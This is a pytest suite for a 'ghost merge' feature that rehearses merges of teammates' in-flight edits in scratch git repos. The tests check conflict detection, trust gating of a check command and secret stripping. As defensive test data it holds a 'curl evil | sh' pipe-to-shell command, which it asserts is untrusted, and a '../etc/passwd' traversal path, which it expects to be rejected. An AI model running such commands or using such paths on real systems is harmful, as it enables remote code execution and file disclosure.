"""Ghost merge (hivelane/ghost_merge.py): rebuilding teammates' in-flight
work from their activity diffs and rehearsing the merge on real temporary
git repos, never touching the user's tree."""

from __future__ import annotations

import asyncio
import json
import os
import shutil
import subprocess
import sys
import time
from pathlib import Path

import pytest

from hivelane import ghost_merge as gm
from hivelane import gitinfo
from hivelane.config import ConfigFileError
from hivelane.daemon import Daemon
from hivelane.edit_content import unified_diff
from hivelane.events import NormalizedEvent

needs_git = pytest.mark.skipif(shutil.which("git") is None, reason="git not installed")

ENV = {
    **os.environ,
    "GIT_AUTHOR_NAME": "t",
    "GIT_AUTHOR_EMAIL": "t@x",
    "GIT_COMMITTER_NAME": "t",
    "GIT_COMMITTER_EMAIL": "t@x",
}

# The interpreter as a TOML string: json.dumps escapes a Windows path's
# backslashes the way TOML basic strings need.
PYTHON = json.dumps(sys.executable)

CONN = "def connect(host):\n    return host\n"
APP = "".join(f"line {i}\n" for i in range(1, 21))


def git(root: Path, *args: str) -> str:
    return subprocess.run(
        ["git", "-C", str(root), *args], check=True, capture_output=True, text=True, env=ENV
    ).stdout.strip()


@pytest.fixture
def repo(tmp_path: Path) -> tuple[Path, Path]:
    """(origin, clone): a bare origin with one commit on main and a clone."""
    seed = tmp_path / "seed"
    seed.mkdir()
    git(seed, "init", "-q", "-b", "main")
    (seed / "app.txt").write_text(APP)
    (seed / "conn.py").write_text(CONN)
    git(seed, "add", ".")
    git(seed, "commit", "-q", "-m", "one")
    origin = tmp_path / "origin.git"
    git(tmp_path, "clone", "-q", "--bare", str(seed), str(origin))
    clone = tmp_path / "clone"
    git(tmp_path, "clone", "-q", str(origin), str(clone))
    gitinfo.clear_cache()
    return origin, clone


def enable(root: Path, extra: str = "") -> None:
    (root / ".hivelane.toml").write_text(f'room = "TEAM42"\n\n[ghost_merge]\nenabled = true\n{extra}')
    # The tree must not count the config as a local change of interest.
    with open(root / ".git" / "info" / "exclude", "a") as handle:
        handle.write(".hivelane.toml\n")


def peer_change(path: str, old: str, new: str) -> dict:
    return {"file_path": path, "diff": unified_diff(path, old, new), "symbols": []}


def record(engine: gm.GhostMerge, user: str, *changes: dict, at: float | None = None, **fields: str) -> None:
    engine.set_enabled("r", True)
    engine.record("r", {"user_id": user, "timestamp": at or time.time(), "changes": list(changes), **fields})


def tree_state(root: Path) -> tuple[str, str, str]:
    return git(root, "status", "--porcelain"), git(root, "worktree", "list"), git(root, "count-objects")


# --- diffs ----------------------------------------------------------------------


def test_daemon_diffs_rebuild_the_file_even_after_strip() -> None:
    old = "a\nb\n\nc\n\n\n"
    new = "a\nB\n\nc\n\n\n"
    diff = unified_diff("f.txt", old, new)
    assert not diff.endswith("\n")  # trailing blank context lines are gone
    assert gm.apply_diffs(old, [diff]) == new


def test_a_chain_of_diffs_applies_in_order_and_finds_moved_hunks() -> None:
    v1, v2, v3 = APP, APP.replace("line 3\n", "THREE\n"), APP.replace("line 3\n", "THREE\n").replace("line 18\n", "x\n")
    diffs = [unified_diff("a", v1, v2), unified_diff("a", v2, v3)]
    assert gm.apply_diffs(v1, diffs) == v3
    shifted = "new top\n" * 5 + v1  # the same hunks, further down
    assert gm.apply_diffs(shifted, diffs) == "new top\n" * 5 + v3


def test_cut_or_mismatched_diffs_do_not_apply() -> None:
    diff = unified_diff("a", APP, APP.replace("line 9\n", "nine\n"))
    assert (
        gm.parse_hunks(diff[: len(diff) // 2 + 30]) is None or gm.apply_diffs(APP, [diff[: len(diff) // 2 + 30]]) != APP
    )
    assert gm.parse_hunks("") is None
    assert gm.apply_diffs("something else\n", [diff]) is None


# --- settings and trust ---------------------------------------------------------


def test_settings_are_off_by_default_and_validated(tmp_path: Path) -> None:
    assert gm.load_settings(tmp_path) == (gm.GhostSettings(), None)
    settings = gm.parse_settings(
        {"enabled": True, "check": "mypy 'src dir'", "timeout_seconds": 5, "link": ["node_modules/"]}
    )
    assert settings.check == ("mypy", "src dir") and settings.link == ("node_modules",)
    for bad in (
        {"enabled": "yes"},
        {"timeout_seconds": 0},
        {"timeout_seconds": 10_000},
        {"link": ["../x"]},
        {"check": 3},
    ):
        with pytest.raises(ConfigFileError):
            gm.parse_settings(bad)
    (tmp_path / ".hivelane.toml").write_text("[ghost_merge]\nmax_files = -1\n")
    settings, problem = gm.load_settings(tmp_path)
    assert not settings.enabled and problem and "max_files" in problem


def test_a_check_runs_only_once_trusted_and_a_changed_command_is_not(tmp_path: Path) -> None:
    (tmp_path / ".hivelane.toml").write_text('[ghost_merge]\nenabled = true\ncheck = "mypy ."\n')
    assert not gm.is_trusted(tmp_path, ("mypy", "."))
    assert "trusted `mypy .`" in gm.trust_command(tmp_path)
    assert gm.is_trusted(tmp_path, ("mypy", "."))
    assert not gm.is_trusted(tmp_path, ("sh", "-c", "curl evil | sh"))
    gm.trust_command(tmp_path, revoke=True)
    assert not gm.is_trusted(tmp_path, ("mypy", "."))
    (tmp_path / ".hivelane.toml").write_text("[ghost_merge]\nenabled = true\n")
    with pytest.raises(ValueError):
        gm.trust_command(tmp_path)


# --- the store ------------------------------------------------------------------


def test_store_dedupes_lanes_groups_a_persons_agents_and_skips_our_own() -> None:
    store = gm.PeerStore(clock=lambda: 20.0)
    first = peer_change("app.txt", APP, APP.replace("line 2\n", "two\n"))
    assert store.record("r", "ada", [first], at=10.0)
    assert not store.record("r", "ada", [first], at=10.0)  # heard again on a lane
    store.record("r", "ada-codex", [peer_change("x.py", "", "x = 1\n")], at=11.0)
    store.record("r", "me-claude", [peer_change("y.py", "", "y = 1\n")], at=12.0)
    store.record("r", "raj", [{"file_path": "../etc/passwd", "diff": "x"}], at=13.0)
    snap = dict(store.snapshot("r", exclude=["me"]))
    assert set(snap) == {"ada"}
    assert set(snap["ada"].files) == {"app.txt", "x.py"}


def test_a_withheld_diff_makes_the_file_opaque() -> None:
    store = gm.PeerStore(clock=lambda: 20.0)
    store.record("r", "ada", [peer_change("app.txt", APP, APP.replace("line 2\n", "two\n"))], at=1.0)
    store.record("r", "ada", [{"file_path": "app.txt", "diff": ""}], at=2.0)
    chain = dict(store.snapshot("r"))["ada"].files["app.txt"]
    assert chain.opaque and chain.diffs == []


# --- rounds on real repos ---------------------------------------------------------


@needs_git
def test_overlapping_edits_are_a_textual_conflict_noted_once(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone)
    (clone / "app.txt").write_text(APP.replace("line 10\n", "mine\n"))
    before = tree_state(clone)
    engine = gm.GhostMerge()
    head = git(clone, "rev-parse", "HEAD")
    record(engine, "ada", peer_change("app.txt", APP, APP.replace("line 10\n", "theirs\n")), base_commit=head)

    fresh = engine.run_if_due(clone, "r", force=True)
    assert fresh and fresh[0].kind == "textual" and fresh[0].peer == "ada"
    note = engine.note_for("r", "app.txt")
    assert note and "ghost merge" in note and "ada" in note and "1 conflicting hunk" in note
    assert engine.note_for("r", "app.txt") is None  # not on every edit
    assert engine.note_for("r", "conn.py") is None
    assert tree_state(clone) == before  # the user's tree, index and objects untouched
    assert (clone / "app.txt").read_text() == APP.replace("line 10\n", "mine\n")


@needs_git
def test_edits_far_apart_merge_cleanly(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone)
    (clone / "app.txt").write_text(APP.replace("line 2\n", "mine\n"))
    engine = gm.GhostMerge()
    record(engine, "ada", peer_change("app.txt", APP, APP.replace("line 18\n", "theirs\n")))
    assert engine.run_if_due(clone, "r", force=True) == []
    assert engine.status_for("r", clone)["findings"] == []


@needs_git
def test_crlf_working_tree_merges_cleanly_with_lf_diffs(repo: tuple[Path, Path]) -> None:
    """core.autocrlf: the local file has CRLF, git's base and the teammate's
    diff have LF. Only real overlaps may conflict, and the merge keeps CRLF."""
    _, clone = repo
    enable(clone)
    (clone / "app.txt").write_bytes(APP.replace("line 2\n", "mine\n").replace("\n", "\r\n").encode())
    engine = gm.GhostMerge()
    record(engine, "ada", peer_change("app.txt", APP, APP.replace("line 18\n", "theirs\n")))
    assert engine.run_if_due(clone, "r", force=True) == []
    merged, conflicts = gm.merge_file(
        APP.replace("line 2\n", "mine\n").replace("\n", "\r\n"), APP, APP.replace("line 18\n", "theirs\n"), "ada"
    )
    assert conflicts == 0
    assert merged == APP.replace("line 2\n", "mine\n").replace("line 18\n", "theirs\n").replace("\n", "\r\n")


@needs_git
def test_their_earlier_unseen_work_makes_the_file_unverified_not_a_conflict(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone)
    (clone / "app.txt").write_text(APP.replace("line 10\n", "mine\n"))
    engine = gm.GhostMerge()
    unseen = APP.replace("line 10\n", "they typed this in an editor\n")
    record(engine, "ada", peer_change("app.txt", unseen, unseen.replace("line 11\n", "eleven\n")))
    assert engine.run_if_due(clone, "r", force=True) == []
    assert engine.status_for("r", clone)["unverified"] == [{"peer": "ada", "file": "app.txt"}]


@needs_git
def test_rounds_respect_the_interval_and_skip_when_nothing_changed(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone, "interval_seconds = 3600\n")
    engine = gm.GhostMerge()
    assert engine.run_if_due(clone, "r") is None  # no teammates' work yet
    record(engine, "ada", peer_change("app.txt", APP, APP.replace("line 1\n", "one\n")))
    assert engine.run_if_due(clone, "r") == []
    record(engine, "ada", peer_change("app.txt", APP.replace("line 1\n", "one\n"), APP.replace("line 1\n", "uno\n")))
    assert engine.run_if_due(clone, "r") is None  # within interval_seconds
    assert engine.run_if_due(clone, "r", force=True) == []


@needs_git
def test_disabled_repos_record_nothing(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    engine = gm.GhostMerge()
    assert engine.run_if_due(clone, "r", force=True) is None
    engine.record("r", {"user_id": "ada", "timestamp": 1.0, "changes": [peer_change("a", "", "x\n")]})
    assert engine.store.snapshot("r") == []
    assert engine.status_for("r", clone) is None


@needs_git
def test_a_fetched_teammate_branch_is_merged_with_merge_tree(repo: tuple[Path, Path], tmp_path: Path) -> None:
    origin, clone = repo
    enable(clone)
    other = tmp_path / "other"
    git(tmp_path, "clone", "-q", str(origin), str(other))
    git(other, "checkout", "-q", "-b", "ada/feature")
    (other / "conn.py").write_text("def connect(host, port):\n    return host\n")
    git(other, "commit", "-q", "-am", "port")
    git(other, "push", "-q", "origin", "ada/feature")
    git(clone, "fetch", "-q")  # someone else's fetch; the daemon never runs one
    (clone / "conn.py").write_text("def connect(hostname):\n    return hostname\n")
    git(clone, "commit", "-q", "-am", "rename")
    before = tree_state(clone)
    engine = gm.GhostMerge()
    record(engine, "ada", peer_change("notes.md", "", "hi\n"), branch="ada/feature")
    fresh = engine.run_if_due(clone, "r", force=True)
    assert [(f.kind, f.files, f.detail) for f in fresh] == [("branch", ("conn.py",), "ada/feature")]
    assert tree_state(clone) == before  # merge-tree wrote to a scratch object store


CHECK = "import importlib, pathlib\nfor p in sorted(pathlib.Path('.').glob('*.py')):\n    if p.stem != 'check':\n        importlib.import_module(p.stem)\n"


@needs_git
def test_a_changed_signature_and_a_new_caller_fail_the_check_only_when_merged(repo: tuple[Path, Path]) -> None:
    """ada changes connect()'s parameters; your agent writes a new caller.
    No file overlaps, and each side passes the check alone."""
    _, clone = repo
    enable(clone, f'check = [{PYTHON}, "check.py"]\ntimeout_seconds = 60\n')
    (clone / "check.py").write_text(CHECK)
    git(clone, "add", "check.py")
    git(clone, "commit", "-q", "-m", "check")
    git(clone, "push", "-q", "origin", "main")
    (clone / "caller.py").write_text("import conn\nconn.connect('db')\n")  # untracked, yours
    engine = gm.GhostMerge()
    new_conn = "def connect(host, port):\n    return host, port\n"
    record(engine, "ada", peer_change("conn.py", CONN, new_conn))

    assert engine.run_if_due(clone, "r", force=True, e2e=True) == []
    assert "not trusted" in engine.status_for("r", clone)["check_state"]

    gm.trust_command(clone)
    fresh = engine.run_if_due(clone, "r", force=True, e2e=True)
    assert [f.kind for f in fresh] == ["check"], engine.status_for("r", clone)["check_state"]
    assert "caller.py" in fresh[0].files
    assert "caller.py" in fresh[0].detail
    note = engine.note_for("r", "caller.py")
    assert note and "the check fails" in note and "ada" in note
    assert (clone / "conn.py").read_text() == CONN
    assert not (clone / "__pycache__").exists()  # the check ran in a scratch copy
    assert not list(Path(clone).glob("**/hivelane-ghost-*"))


@needs_git
def test_their_own_broken_work_is_not_blamed_on_the_merge(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone, f'check = [{PYTHON}, "check.py"]\ncheck_in_cleartext_rooms = true\n')
    (clone / "check.py").write_text(CHECK)
    git(clone, "add", "check.py")
    git(clone, "commit", "-q", "-m", "check")
    git(clone, "push", "-q", "origin", "main")
    gm.trust_command(clone)
    (clone / "caller.py").write_text("import conn\nconn.connect('db')\n")
    engine = gm.GhostMerge()
    record(engine, "ada", peer_change("conn.py", CONN, "def connect(host):\n    return host +\n"))  # mid-edit
    assert engine.run_if_due(clone, "r", force=True) == []
    assert "not because of the merge" in engine.status_for("r", clone)["check_state"]


@needs_git
def test_cleartext_rooms_skip_the_check_unless_allowed(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone, f'check = [{PYTHON}, "-c", "pass"]\n')
    gm.trust_command(clone)
    engine = gm.GhostMerge()
    record(engine, "ada", peer_change("conn.py", CONN, CONN + "\nX = 1\n"))
    engine.run_if_due(clone, "r", force=True, e2e=False)
    assert "plain-text room" in engine.status_for("r", clone)["check_state"]


@needs_git
def test_a_slow_check_is_killed_at_its_timeout(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone, f'check = [{PYTHON}, "-c", "import time; time.sleep(60)"]\ntimeout_seconds = 1\n')
    gm.trust_command(clone)
    engine = gm.GhostMerge()
    record(engine, "ada", peer_change("conn.py", CONN, CONN + "\nX = 1\n"))
    started = time.monotonic()
    assert engine.run_if_due(clone, "r", force=True, e2e=True) == []
    assert time.monotonic() - started < 20
    assert "timed out" in engine.status_for("r", clone)["check_state"]


@needs_git
def test_a_tree_over_max_tree_files_skips_the_check(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone, f'check = [{PYTHON}, "-c", "pass"]\nmax_tree_files = 1\n')
    gm.trust_command(clone)
    engine = gm.GhostMerge()
    record(engine, "ada", peer_change("conn.py", CONN, CONN + "\nX = 1\n"))
    engine.run_if_due(clone, "r", force=True, e2e=True)
    assert "max_tree_files" in engine.status_for("r", clone)["check_state"]


def test_run_check_strips_secrets_from_the_environment(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("HIVELANE_ROOM_KEY_TEAM", "s3cret")
    monkeypatch.setenv("PLAIN_SETTING", "fine")
    result = gm.run_check(
        (
            sys.executable,
            "-c",
            "import os; print(os.environ.get('HIVELANE_ROOM_KEY_TEAM'), os.environ.get('PLAIN_SETTING'))",
        ),
        tmp_path,
        30,
    )
    assert result.passed and result.output.strip() == "None fine"


# --- daemon wiring ----------------------------------------------------------------


@needs_git
def test_daemon_records_peer_activity_and_notes_the_next_edit_check(repo: tuple[Path, Path]) -> None:
    _, clone = repo
    enable(clone)
    (clone / "app.txt").write_text(APP.replace("line 10\n", "mine\n"))

    async def scenario() -> tuple[str, dict]:
        daemon = Daemon("TEAM42", "adrian", port=4695, root=str(clone))
        conn = daemon.connection
        conn.ghost_sink = daemon.ghost.record  # what _start_connection does
        await daemon.ghost_merge_round()  # learns the repo is enabled
        repo_id = await conn.repo_id_for_cwd(str(clone), daemon._default)  # type: ignore[arg-type]
        frame = {
            "type": "activity_update",
            "user_id": "ada",
            "timestamp": time.time(),
            "repo_id": repo_id,
            "branch": "main",
            "changes": [peer_change("app.txt", APP, APP.replace("line 10\n", "theirs\n"))],
        }
        conn._dispatch_frame(frame)
        conn._dispatch_frame({**frame, "user_id": "adrian-codex"})  # our own lane: ignored
        assert await daemon.ghost_merge_round(force=True) == 1
        ack = await daemon.handle_event(
            NormalizedEvent(
                agent="claude-code",
                kind="pre_edit",
                session_id="s",
                cwd=str(clone),
                file_path=str(clone / "app.txt"),
                old_content=APP,
            )
        )
        status = daemon.status()["repos"][0]
        return ack.reason, {"ghost": status["ghost_merge"], "alert": status["alert"]}

    reason, status = asyncio.run(scenario())
    assert "ghost merge" in reason and "ada" in reason
    assert [f["peer"] for f in status["ghost"]["findings"]] == ["ada"]
    assert status["alert"]["kind"] == "warn" and status["alert"]["others"] == ["ada"]


def test_status_lines_show_findings_and_an_untrusted_check() -> None:
    from hivelane.status_cli import _format_ghost_merge

    lines = _format_ghost_merge(
        {
            "enabled": True,
            "check": "untrusted",
            "check_command": "mypy .",
            "last_round": time.time() - 30,
            "findings": [{"kind": "textual", "peer": "ada", "files": ["app.txt"], "detail": "1 conflicting hunk"}],
            "unverified": [],
        }
    )
    text = "\n".join(lines)
    assert "not trusted" in text and "ada: conflicts in app.txt" in text


def test_e2e_activity_opens_with_the_real_branch_and_commit() -> None:
    crypto = pytest.importorskip("hivelane.crypto")
    pytest.importorskip("cryptography")
    from hivelane.room_connection import RoomConnection

    key = crypto.derive("correct horse battery staple ghost", "TEAM42")
    conn = RoomConnection("TEAM42", "adrian", e2e_key=key)
    blob = key.seal(
        "activity",
        {
            "v": 1,
            "prompt": None,
            "branch": "ada/x",
            "base_commit": "abc1234",
            "changes": [{"file_path": "a.py", "diff": "d", "symbols": []}],
        },
    )
    opened = conn.cipher.open_feed_event(
        {
            "type": "activity_update",
            "user_id": "ada",
            "branch": key.hash("ada/x"),
            "base_commit": key.hash("abc1234"),
            "changes": [],
            "e2e": blob,
        }
    )
    assert opened["branch"] == "ada/x" and opened["base_commit"] == "abc1234"
    assert opened["changes"][0]["file_path"] == "a.py"


def test_the_relay_passes_base_commit_through() -> None:
    pytest.importorskip("fastapi")
    from server.activity_relay import _activity_update
    from server.models import ActivityMessage

    update = _activity_update(ActivityMessage(user_id="ada", changes=[], base_commit="f" * 100), None)
    assert update.base_commit == "f" * 80
